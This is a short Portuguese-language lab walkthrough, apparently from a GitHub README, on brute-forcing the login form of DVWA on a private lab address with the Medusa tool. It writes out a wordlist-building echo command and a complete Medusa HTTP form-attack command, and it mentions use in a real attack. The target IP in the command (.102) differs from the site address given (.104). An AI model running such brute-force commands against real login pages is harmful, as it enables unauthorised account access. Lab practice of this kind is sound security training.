Iremos iniciar acessando o site que iremos atacar = http://192.168.56.104/dvwa/login.php

Ao clicar F12 dentro do site, conseguirá visualizar os Post e Get onde foi adicionado o login e senha do site 

<img width="1717" height="615" alt="image" src="https://github.com/user-attachments/assets/83755bb2-107e-47f1-bb90-24647d8234c1" />

Como criamos as wordlist na etapa anterior, não será necessário criar agora, mas em um ataque real, você poderá incluir varias combinações através do script " echo -e "user\nmsfadmin\nadmin\nroot" > users.txt"

Para iniciar o ataque utilize o seguinte comando: 

medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

O primeiro a retornar "sucesso" será o acesso correto e conseguirá acessar o site em questão:

<img width="626" height="78" alt="image" src="https://github.com/user-attachments/assets/6c880408-1f19-4303-9d60-6ce1ea084d72" />

<img width="1489" height="743" alt="image" src="https://github.com/user-attachments/assets/3b962d90-74f3-4042-88c0-d3b17aa5fbea" />

